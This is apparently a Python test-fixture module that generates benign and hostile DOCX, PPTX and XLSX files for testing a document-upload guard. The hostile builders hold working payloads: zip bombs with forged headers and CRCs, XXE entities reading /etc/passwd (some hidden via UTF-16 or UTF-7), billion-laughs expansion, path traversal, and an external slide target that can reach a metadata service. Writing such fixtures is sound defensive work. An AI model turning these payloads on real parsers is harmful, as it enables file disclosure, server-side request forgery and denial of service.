"""Documents built at test time — nothing binary is committed (the repo guard scans every blob, and
a committed zip bomb is a zip bomb).

Two sets. The **benign** set is the smallest valid DOCX, PPTX and XLSX that still have the shapes
real files have: a sentence split across runs, a table between paragraphs, a tracked deletion, a
reordered deck whose notes part is numbered differently from its slide, shared *and* inline strings,
a sparse row. The **hostile** set is one file per guard in ``phiuto.documents``; each is otherwise a
valid document, so a refusal can only come from the one thing that is wrong with it.

Every company and person here is invented and lives on the reserved ``.example`` TLD.
"""

from __future__ import annotations

import io
import struct
import zipfile
import zlib

W = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
A = "http://schemas.openxmlformats.org/drawingml/2006/main"
P = "http://schemas.openxmlformats.org/presentationml/2006/main"
S = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
REL = "http://schemas.openxmlformats.org/package/2006/relationships"
CT = "http://schemas.openxmlformats.org/package/2006/content-types"
MC = "http://schemas.openxmlformats.org/markup-compatibility/2006"
DECL = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'

# The sentence the grounding proof uses: quotes, an ampersand, angle brackets, å/ä/ö and a two-letter title.
HARD_SENTENCE = 'VD Åsa Öberg-Testperson säger: "Vi valde <Nordlys> & inget annat – det är \'rätt\' val för oss."'


def zip_bytes(parts: dict[str, str | bytes], compression: int = zipfile.ZIP_DEFLATED) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", compression) as archive:
        for member, content in parts.items():
            archive.writestr(member, content)
    return buffer.getvalue()


def xml_text(text: str) -> str:
    return text.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def content_types(*overrides: tuple[str, str]) -> str:
    items = "".join(f'<Override PartName="{part}" ContentType="{kind}"/>' for part, kind in overrides)
    return (f'{DECL}<Types xmlns="{CT}"><Default Extension="rels" ContentType="application/vnd.openxmlformats-'
            f'package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/>{items}</Types>')


def relationships(*rels: tuple[str, str, str] | tuple[str, str, str, str]) -> str:
    """``(id, type tail, target[, "External"])``."""
    items = "".join(
        f'<Relationship Id="{rel[0]}" Type="{R}/{rel[1]}" Target="{rel[2]}"'
        + (f' TargetMode="{rel[3]}"' if len(rel) > 3 else "") + "/>" for rel in rels)
    return f'{DECL}<Relationships xmlns="{REL}">{items}</Relationships>'


def package_rels(target: str) -> str:
    return relationships(("rId1", "officeDocument", target))


# ── DOCX ──────────────────────────────────────────────────────────────────────

DOCX_MAIN_TYPE = "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"


def w_p(*runs: str) -> str:
    return "<w:p>" + "".join(f'<w:r><w:t xml:space="preserve">{xml_text(run)}</w:t></w:r>' for run in runs) + "</w:p>"


def w_document(body: str) -> str:
    return f'{DECL}<w:document xmlns:w="{W}" xmlns:r="{R}" xmlns:mc="{MC}"><w:body>{body}<w:sectPr/></w:body></w:document>'


DOCX_BODY = (
    # a tab stop definition must not read as a tab; the sentence is split across runs mid-word
    '<w:p><w:pPr><w:tabs><w:tab w:val="left" w:pos="720"/></w:tabs></w:pPr>'
    '<w:r><w:t xml:space="preserve">Nordlys Lager säljer lagerstyrning till tillverk</w:t></w:r>'
    '<w:r><w:rPr><w:b/></w:rPr><w:t>ande företag i Norden.</w:t></w:r></w:p>'
    + w_p(HARD_SENTENCE)
    + "<w:tbl><w:tblPr/>"
      "<w:tr>" + "".join(f"<w:tc>{w_p(cell)}</w:tc>" for cell in ("Kund", "Bransch")) + "</w:tr>"
      "<w:tr>" + "".join(f"<w:tc>{w_p(cell)}</w:tc>" for cell in ("Hallsta Verkstad AB", "Verkstadsindustri")) + "</w:tr>"
      "</w:tbl>"
    # a tracked deletion is not text; the compatibility copy of a text box is not read twice
    + '<w:p><w:r><w:t xml:space="preserve">Inte för </w:t></w:r><w:del><w:r><w:delText>små </w:delText></w:r></w:del>'
      "<w:r><w:t>detaljhandlare.</w:t></w:r></w:p>"
    + "<w:p><w:r><mc:AlternateContent><mc:Choice><w:txbxContent>" + w_p("Textruta: leverans inom 48 timmar.")
    + "</w:txbxContent></mc:Choice><mc:Fallback><w:txbxContent>" + w_p("Textruta: leverans inom 48 timmar.")
    + "</w:txbxContent></mc:Fallback></mc:AlternateContent></w:r></w:p>"
    + w_p("Sista stycket efter tabellen.")
)


def docx_bytes(body: str = DOCX_BODY, *, rels: str | None = None, extra: dict[str, str | bytes] | None = None,
               main_type: str = DOCX_MAIN_TYPE, document: str | None = None) -> bytes:
    """A valid DOCX: body, one header, one footer and — like most real documents — an external
    hyperlink, which is never followed and is no reason to refuse."""
    parts: dict[str, str | bytes] = {
        "[Content_Types].xml": content_types(("/word/document.xml", main_type)),
        "_rels/.rels": package_rels("word/document.xml"),
        "word/document.xml": document if document is not None else w_document(body),
        "word/_rels/document.xml.rels": rels if rels is not None else relationships(
            ("rId1", "header", "header1.xml"), ("rId2", "footer", "footer1.xml"),
            ("rId3", "hyperlink", "https://nordlys.example/kunder", "External")),
        "word/header1.xml": f'{DECL}<w:hdr xmlns:w="{W}">{w_p("Nordlys Lager AB — produktblad")}</w:hdr>',
        "word/footer1.xml": f'{DECL}<w:ftr xmlns:w="{W}">{w_p("nordlys.example · konfidentiellt")}</w:ftr>',
    }
    parts.update(extra or {})
    return zip_bytes(parts)


# ── PPTX ──────────────────────────────────────────────────────────────────────


def a_p(text: str) -> str:
    return f"<a:p><a:r><a:t>{xml_text(text)}</a:t></a:r></a:p>"


def shape(*paragraphs: str, placeholder: str = "") -> str:
    ph = f'<p:nvPr><p:ph type="{placeholder}"/></p:nvPr>' if placeholder else "<p:nvPr/>"
    return (f'<p:sp><p:nvSpPr><p:cNvPr id="2" name="s"/><p:cNvSpPr/>{ph}</p:nvSpPr><p:spPr/>'
            f'<p:txBody><a:bodyPr/>{"".join(a_p(text) for text in paragraphs)}</p:txBody></p:sp>')


def slide_xml(*shapes: str, root: str = "sld") -> str:
    return (f'{DECL}<p:{root} xmlns:p="{P}" xmlns:a="{A}" xmlns:r="{R}"><p:cSld><p:spTree>{"".join(shapes)}'
            f"</p:spTree></p:cSld></p:{root}>")


def pptx_bytes(*, order: tuple[int, ...] | None = (10, 1, 2), extra: dict[str, str | bytes] | None = None) -> bytes:
    """Three slides stored as slide1, slide2 and slide10. ``order`` is the deck's running order in
    ``sldIdLst`` — by default the presenter moved slide10 to the front; ``None`` leaves the order
    out, so only the file numbers remain. Slide 2's notes live in notesSlide1: numbers do not match."""
    slides = {
        1: slide_xml(shape("Problemet", placeholder="title"), shape("Plocklistor på papper", "Fel i var femte order")),
        2: slide_xml(shape("Lösningen", placeholder="title"), shape("Nordlys Lager"), shape("2", placeholder="sldNum"),
                     shape("Konfidentiellt", placeholder="ftr")),
        10: slide_xml(shape("Kundcase: Hallsta Verkstad AB", placeholder="title"), shape(HARD_SENTENCE)),
    }
    parts: dict[str, str | bytes] = {
        "[Content_Types].xml": content_types(
            ("/ppt/presentation.xml", "application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml")),
        "_rels/.rels": package_rels("ppt/presentation.xml"),
        "ppt/slides/_rels/slide2.xml.rels": relationships(("rId1", "notesSlide", "../notesSlides/notesSlide1.xml")),
        "ppt/notesSlides/notesSlide1.xml": slide_xml(
            shape(placeholder="sldImg"), shape("Säg detta: piloten tar fyra veckor.", placeholder="body"),
            shape("2", placeholder="sldNum"), root="notes"),
    }
    for number, xml in slides.items():
        parts[f"ppt/slides/slide{number}.xml"] = xml
    ids = "".join(f'<p:sldId id="{256 + i}" r:id="rId{number}"/>' for i, number in enumerate(order or ()))
    parts["ppt/presentation.xml"] = (f'{DECL}<p:presentation xmlns:p="{P}" xmlns:r="{R}">'
                                     f"<p:sldIdLst>{ids}</p:sldIdLst></p:presentation>")
    if order:
        parts["ppt/_rels/presentation.xml.rels"] = relationships(
            *((f"rId{number}", "slide", f"slides/slide{number}.xml") for number in order))
    parts.update(extra or {})
    return zip_bytes(parts)


# ── XLSX ──────────────────────────────────────────────────────────────────────

SHARED = ["Kund", "Webbplats", "Hallsta Verkstad AB", "Dalarna Mekan AB"]


def xlsx_bytes(extra_rows: int = 0, *, extra: dict[str, str | bytes] | None = None,
               compression: int = zipfile.ZIP_DEFLATED) -> bytes:
    """Two sheets, "Kunder" and "Mål". Shared strings (one as rich-text runs with a phonetic guide
    that must not be read), an inline string, a number, and a sparse row whose only cell is in column B."""
    strings = "".join(f"<si><t>{xml_text(text)}</t></si>" for text in SHARED[:3])
    strings += "<si><r><t>Dalarna </t></r><r><t>Mekan AB</t></r><rPh><t>FONETIK</t></rPh></si>"
    filler = "".join(f'<row r="{i}"><c r="A{i}" t="inlineStr"><is><t>Fyllnad {i} AB</t></is></c></row>'
                     for i in range(5, 5 + extra_rows))
    sheet1 = (f'{DECL}<worksheet xmlns="{S}"><sheetData>'
              '<row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1" t="s"><v>1</v></c></row>'
              '<row r="2"><c r="A2" t="s"><v>2</v></c><c r="B2" t="inlineStr"><is><t>hallsta-verkstad.example</t></is></c>'
              '<c r="C2"><v>180</v></c></row>'
              '<row r="3"><c r="A3" t="s"><v>3</v></c></row>'
              '<row r="4"><c r="B4" t="inlineStr"><is><t>dalarna-mekan.example</t></is></c></row>'
              f"{filler}</sheetData></worksheet>")
    sheet2 = (f'{DECL}<worksheet xmlns="{S}"><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>Company</t></is></c></row>'
              '<row r="2"><c r="A2" t="inlineStr"><is><t>Värmland Stål AB</t></is></c></row></sheetData></worksheet>')
    parts: dict[str, str | bytes] = {
        "[Content_Types].xml": content_types(
            ("/xl/workbook.xml", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml")),
        "_rels/.rels": package_rels("xl/workbook.xml"),
        "xl/workbook.xml": (f'{DECL}<workbook xmlns="{S}" xmlns:r="{R}"><sheets><sheet name="Kunder" sheetId="1" r:id="rId1"/>'
                            '<sheet name="Mål" sheetId="2" r:id="rId2"/></sheets></workbook>'),
        "xl/_rels/workbook.xml.rels": relationships(("rId1", "worksheet", "worksheets/sheet1.xml"),
                                                    ("rId2", "worksheet", "worksheets/sheet2.xml"),
                                                    ("rId3", "sharedStrings", "sharedStrings.xml")),
        "xl/sharedStrings.xml": f'{DECL}<sst xmlns="{S}">{strings}</sst>',
        "xl/worksheets/sheet1.xml": sheet1,
        "xl/worksheets/sheet2.xml": sheet2,
    }
    parts.update(extra or {})
    return zip_bytes(parts, compression)


# ── a customer list with people in it ─────────────────────────────────────────

# Planted person data: none of it may survive parse_company_list. The phone numbers are from the
# range the Swedish regulator reserves for fiction.
PLANTED_PEOPLE = ["Karin", "Testperson-Lind", "Sven", "Fiktivsson", "Tove", "Syntetsson", "Gunnar", "Påhittsson",
                  "karin.lind", "sven.fiktivsson", "tove.s", "gunnar.pahittsson", "privat.person",
                  "070-174 06 05", "070-174 06 06", "+46 70 174 06 07", "0701740608", "Inköpschef", "VD", "Logistikchef"]


def customer_csv() -> bytes:
    """A CRM export as a Nordic Excel writes it: semicolons, a BOM, people in most columns. The third
    row has a freemail address (no company domain to learn), the last repeats the first in another case."""
    rows = [
        "Förnamn;Efternamn;Titel;Företag;E-post;Telefon;Webbplats",
        "Karin;Testperson-Lind;Inköpschef;Hallsta Verkstad AB;karin.lind@hallsta-verkstad.example;070-174 06 05;"
        "https://www.hallsta-verkstad.example/om-oss",
        "Sven;Fiktivsson;VD;Dalarna Mekan AB;sven.fiktivsson@dalarna-mekan.example;070-174 06 06;",
        "Tove;Syntetsson;Logistikchef;Värmland Stål AB;tove.s@gmail.com;+46 70 174 06 07;",
        "Gunnar;Påhittsson;VD;HALLSTA VERKSTAD AB;gunnar.pahittsson@hallsta-verkstad.example;0701740608;"
        "hallsta-verkstad.example",
        ";;;;privat.person@outlook.com;;",
    ]
    return ("﻿" + "\r\n".join(rows) + "\r\n").encode("utf-8")


# ── the hostile set ───────────────────────────────────────────────────────────


def bomb_by_declared_size() -> bytes:
    """Honest headers, absurd total: nine 10 MB parts of zeros (90 MB declared, a few KB on the wire)."""
    return docx_bytes(extra={f"word/media/image{i}.bin": bytes(10 * 1024 * 1024) for i in range(9)})


def bomb_by_ratio() -> bytes:
    """One honest 30 MB part that compresses ~1000:1 — under the total cap, far over the ratio cap."""
    return docx_bytes(extra={"word/media/image1.bin": bytes(30 * 1024 * 1024)})


def bomb_with_lying_header(declared: int = 1_000, *, forge_crc: bool = False) -> bytes:
    """The body really inflates to 30 MB, but both of its headers claim ``declared`` bytes — so every
    rule that trusts the directory passes, and only a reader that counts for itself stays bounded.
    ``forge_crc`` also makes the checksum match the first ``declared`` bytes, so not even the zip
    layer has a reason to complain."""
    body = w_document(w_p("x" * 1024) * 29_000)
    assert len(body) > 29 * 1024 * 1024
    raw = bytearray(zip_bytes({
        "[Content_Types].xml": content_types(("/word/document.xml", DOCX_MAIN_TYPE)),
        "_rels/.rels": package_rels("word/document.xml"),
        "word/document.xml": body,
    }))
    name = b"word/document.xml"
    central = raw.rfind(b"PK\x01\x02", 0, raw.rfind(name))
    local = raw.find(b"PK\x03\x04", 0, raw.find(name) + 1)
    while raw[local + 30: local + 30 + len(name)] != name:
        local = raw.find(b"PK\x03\x04", local + 4)
    struct.pack_into("<I", raw, central + 24, declared)     # uncompressed size, central directory
    struct.pack_into("<I", raw, local + 22, declared)       # uncompressed size, local header
    if forge_crc:
        crc = zlib.crc32(body.encode()[:declared])
        struct.pack_into("<I", raw, central + 16, crc)
        struct.pack_into("<I", raw, local + 14, crc)
    return bytes(raw)


def too_many_members(count: int = 2_001) -> bytes:
    return docx_bytes(extra={f"customXml/item{i}.xml": "<a/>" for i in range(count)})


def xxe_docx(target: str = "file:///etc/passwd") -> bytes:
    """The classic: an external entity pointing at a local file, referenced from the body."""
    document = (f'<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE w:document [<!ENTITY xxe SYSTEM "{target}">]>'
                f'<w:document xmlns:w="{W}"><w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body></w:document>')
    return docx_bytes(document=document)


def billion_laughs_docx() -> bytes:
    entities = '<!ENTITY a0 "ha">' + "".join(
        f'<!ENTITY a{i} "{f"&a{i - 1};" * 10}">' for i in range(1, 10))
    document = (f'<?xml version="1.0"?><!DOCTYPE w:document [{entities}]><w:document xmlns:w="{W}"><w:body>'
                "<w:p><w:r><w:t>&a9;</w:t></w:r></w:p></w:body></w:document>")
    return docx_bytes(document=document)


def doctype_docx() -> bytes:
    """A bare DOCTYPE with no entity at all — still never found in a genuine Office file."""
    return docx_bytes(document=f'<?xml version="1.0"?><!DOCTYPE w:document SYSTEM "https://evil.example/x.dtd">'
                               f'<w:document xmlns:w="{W}"><w:body>{w_p("text")}</w:body></w:document>')


def utf16_doctype_docx() -> bytes:
    """The same attack written in UTF-16, where a scan for the ASCII bytes of ``<!DOCTYPE`` finds nothing."""
    document = (f'<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE d [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                f'<w:document xmlns:w="{W}"><w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body></w:document>')
    return docx_bytes(extra={"word/document.xml": document.encode("utf-16")})


ENTITY_MARKER = "ENTITY-EXPANDED"


def entity_workbook(encoding: str = "utf-8") -> bytes:
    """``xl/workbook.xml`` with its sheet *named* by an internal entity. An attribute value is the one
    place libxml2 expands an entity even under the hardened options — so this part shows what reaches
    the text once the byte gate in front of the parser has been walked around."""
    xml = (f'<?xml version="1.0"?><!DOCTYPE workbook [<!ENTITY i "{ENTITY_MARKER}">]><workbook xmlns="{S}" '
           f'xmlns:r="{R}"><sheets><sheet name="&i;" sheetId="1" r:id="rId1"/></sheets></workbook>')
    return xml.encode(encoding)


def other_encoding_xlsx(encoding: str = "utf-16-le") -> bytes:
    """The DOCTYPE in UTF-16 or UTF-32 with NO byte-order mark. Little-endian, the part still begins
    with the byte ``<``; there is no ASCII ``encoding=`` to read; and libxml2 detects the encoding
    from the first four bytes all the same."""
    return xlsx_bytes(extra={"xl/workbook.xml": entity_workbook(encoding)})


def long_cell_reference_xlsx(letters: int = 400_000) -> bytes:
    """One cell whose ``r=`` reference is ``letters`` capital letters. Excel's widest real column is
    "XFD" — three letters — and the reference is read column-first, so every letter past the third is
    pure cost: the reader accumulates into a Python int that grows with the length, which makes the
    loop quadratic. Nothing else in the file is wrong, so what this measures is only that bound.
    Stored rather than deflated: a run of one letter compresses far past the ratio the package guard
    allows, and a file refused as a bomb would never reach the reader under test."""
    reference = "A" * letters
    sheet = (f'{DECL}<worksheet xmlns="{S}"><sheetData>'
             f'<row r="1"><c r="{reference}1" t="inlineStr"><is><t>Hallsta Verkstad AB</t></is></c></row>'
             '<row r="2"><c r="A2" t="inlineStr"><is><t>Dalarna Mekan AB</t></is></c></row>'
             "</sheetData></worksheet>")
    return xlsx_bytes(extra={"xl/worksheets/sheet1.xml": sheet}, compression=zipfile.ZIP_STORED)


def utf7_padded_docx(padding: int = 300) -> bytes:
    """UTF-7 spells ``<!`` as ``+ADwAIQ-``: pure ASCII, and no ``<!DOCTYPE`` anywhere in the bytes. The
    declaration that gives the encoding away is pushed out of a 256-byte look with legal white space."""
    document = (f'<?xml version="1.0"{" " * padding}encoding="UTF-7"?>+ADwAIQ-DOCTYPE d +AFsAPAAh-ENTITY xxe SYSTEM '
                f'+ACI-file:///etc/passwd+ACIAPgBdAD4-<w:document xmlns:w="{W}"><w:body><w:p><w:r><w:t>+ACY-xxe;</w:t>'
                "</w:r></w:p></w:body></w:document>")
    return docx_bytes(document=document)


def spoofed_member_count_docx(count: int = 20_000) -> bytes:
    """``count`` empty parts, under an end-of-central-directory record that claims there is one.
    ``zipfile`` never reads that field — it walks the directory by its size — so a guard that trusts
    the record lets every part be built into an object before the real list is counted."""
    raw = bytearray(docx_bytes(extra={f"customXml/item{i}.xml": b"" for i in range(count)}))
    record = raw.rfind(b"PK\x05\x06")
    struct.pack_into("<HH", raw, record + 8, 1, 1)      # parts on this disk, parts in total
    return bytes(raw)


def macro_docx() -> bytes:
    """A .docm in everything but name: the macro-enabled content type and a VBA project part."""
    return docx_bytes(main_type="application/vnd.ms-word.document.macroEnabled.main+xml",
                      extra={"word/vbaProject.bin": b"\xd0\xcf\x11\xe0 not a real project"})


def macro_by_part_only_docx() -> bytes:
    """The content type lies ("an ordinary document"); the VBA project is there all the same."""
    return docx_bytes(extra={"word/vbaProject.bin": b"\xd0\xcf\x11\xe0 not a real project"})


def cfb_bytes() -> bytes:
    """The compound-file header of a legacy .doc/.xls/.ppt — and of any password-protected OOXML file."""
    return bytes.fromhex("d0cf11e0a1b11ae1") + bytes(504)


def plain_zip() -> bytes:
    return zip_bytes({"readme.txt": "just an archive", "kunder.csv": "Företag\nHallsta Verkstad AB\n"})


def exe_bytes() -> bytes:
    """The start of a Windows executable (DOS stub + PE signature) — uploaded as ``offert.pdf``."""
    return b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff" + bytes(46) + b"\x80\x00\x00\x00" + bytes(64) + b"PE\x00\x00"


def png_bytes() -> bytes:
    return b"\x89PNG\r\n\x1a\n" + bytes(32)


def traversal_docx() -> bytes:
    return docx_bytes(extra={"../../../../tmp/phiuto-traversal.txt": "should never be written anywhere"})


def external_template_docx() -> bytes:
    """NOT in the hostile set, on purpose. Word writes an external ``attachedTemplate`` into every
    document made from a template, so this is what a client's real one-pager looks like; a remote
    one is how a weaponised DOCX attacks *Word*. Phiuto never follows it, so it is read, not refused."""
    return docx_bytes(extra={"word/_rels/settings.xml.rels": relationships(
        ("rId1", "attachedTemplate", "https://evil.example/template.dotm", "External"))})


def external_slide_pptx(target: str = "file:///etc/passwd") -> bytes:
    """A deck whose first slide is declared to live outside the package. A reader that follows
    relationship targets would open a local file — or, with an ``http://169.254.169.254/…`` target,
    make the server call its own metadata service."""
    return pptx_bytes(extra={"ppt/_rels/presentation.xml.rels": relationships(
        ("rId10", "slide", target, "External"), ("rId1", "slide", "slides/slide1.xml"),
        ("rId2", "slide", "slides/slide2.xml"))})


def encrypted_member_docx() -> bytes:
    """A zip whose body part has the "encrypted" flag set (classic ZipCrypto)."""
    raw = bytearray(docx_bytes())
    name = b"word/document.xml"
    central = raw.rfind(b"PK\x01\x02", 0, raw.rfind(name))
    struct.pack_into("<H", raw, central + 8, struct.unpack_from("<H", raw, central + 8)[0] | 0x1)
    return bytes(raw)
